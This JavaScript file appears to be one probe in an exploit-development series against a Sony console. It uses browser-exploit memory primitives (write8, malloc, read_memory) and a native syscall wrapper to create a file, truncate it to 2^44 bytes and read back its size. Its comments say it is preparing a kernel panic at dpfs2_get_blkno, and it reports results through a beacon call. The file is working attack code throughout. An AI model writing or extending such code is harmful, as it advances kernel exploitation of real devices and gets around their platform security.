// probe555 — PFS/DPFS2 P1a: 2^44 truncate + true-size oracle (safe; NO pread).
//
// probe554 (run 1563) proved ftruncate(4 GiB) is real (lseek = 0x100000000)
// and mapped the Sony struct stat (inode at +0x00, mode at +0x08, times at
// +0x14/+0x24/+0x34; st_size is not in the first 0x40 bytes).
//
// P1a raises the size to 2^44 with no block access:
//   ftruncate(fd, 0x1000_0000_0000); lseek(SEEK_END); fstat; close; unlink.
// If lseek returns 0x100000000000 and the console survives, the mount permits
// the size that makes dpfs2_get_blkno's lbn = 0xffffffff reachable. The actual
// panic test (pread at 2^44-1) is probe556, a separate cold-console run.
const P555_SYS = {
  open: 0x5,
  close: 0x6,
  unlink: 0xa,
  fstat: 0xbd,
  ftruncate: 0x1e0,
  lseek: 0x1de,
};
const P555_PATH_ABS = '/user/system/webkit/webbrowser/p1_555';
const P555_PATH_REL = 'user/system/webkit/webbrowser/p1_555';

let p555_abs = 0;
let p555_rel = 0;
let p555_st = 0;
let p555_fd = -1;
let p555_path = 0;

function p555_str(addr, s) {
  for (let i = 0; i < s.length; i++) write8(addr + i, s.charCodeAt(i));
  write8(addr + s.length, 0);
}

function poc_prepare() {
  p555_abs = malloc(0x80);
  p555_rel = malloc(0x80);
  p555_st = malloc(0x78);
  p555_str(p555_abs, P555_PATH_ABS);
  p555_str(p555_rel, P555_PATH_REL);
  for (let i = 0; i < 0x78; i++) write8(p555_st + i, 0xcc);
  globalThis.POC_ROUNDS = 2;
  globalThis.PROBE_OUTPUTS = [{ addr: p555_st, length: 0x78, tag: 'stat' }];
  globalThis.POC_OUTPUT_EACH_ROUND = true;
}

function poc_run() {
  const t = native_context.targets;
  const R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  const S = (id, args, tag) => ({ rax: id, address: t.syscall_wrapper, args, tag });
  const O_CREAT_RDWR = 0x202;
  const MODE = 0x1a4;

  if (R === 0) return [
    S(P555_SYS.open, [p555_abs, O_CREAT_RDWR, MODE], 'open_abs'),
    S(P555_SYS.open, [p555_rel, O_CREAT_RDWR, MODE], 'open_rel'),
    ER,
  ];

  if (R === 1) {
    if (p555_fd < 0) return [ER];
    return [
      S(P555_SYS.ftruncate, [p555_fd, 0x100000000000], 'ftruncate_2p44'),
      S(P555_SYS.lseek, [p555_fd, 0, 2], 'lseek_end'),
      S(P555_SYS.fstat, [p555_fd, p555_st], 'fstat'),
      ER,
      S(P555_SYS.close, [p555_fd], 'close'),
      S(P555_SYS.unlink, [p555_path], 'unlink'),
    ];
  }
  return [ER];
}

function p555_num(x) {
  if (x === null || x === undefined) return -2;
  return Number(BigInt.asIntN(64, x));
}
function p555_hexnum(x) {
  const v = p555_num(x);
  if (v < 0) return String(v);
  return '0x' + v.toString(16);
}
function p555_errno(x) {
  try {
    const p = BigInt.asUintN(64, x);
    if (p < 0x800000000n || p >= 0x900000000n) return -1;
    return read_uint32(read_memory(Number(p), 4, 'p555e'), 0);
  } catch (e) {
    return -1;
  }
}

function poc_done() {
  const v = globalThis.POC_PREV;
  const R = globalThis.POC_ROUND;
  if (R === 0) {
    const a = p555_num(v[1]);
    const r = p555_num(v[2]);
    if (a >= 0) { p555_fd = a; p555_path = p555_abs; }
    else if (r >= 0) { p555_fd = r; p555_path = p555_rel; }
    else { p555_fd = -1; p555_path = 0; }
    beacon('P555O', `abs=${a}|rel=${r}|use=${p555_fd}|errno=${p555_errno(v[3])}`);
    return false;
  }
  if (R === 1) {
    if (p555_fd < 0) { beacon('P555', 'nofd'); return false; }
    beacon(
      'P555',
      `trunc=${p555_num(v[1])}|lseek=${p555_hexnum(v[2])}|fstat=${p555_num(v[3])}` +
        `|errno=${p555_errno(v[4])}|close=${p555_num(v[5])}|unlink=${p555_num(v[6])}`,
    );
    return false;
  }
  return false;
}

function poc_finish() {}
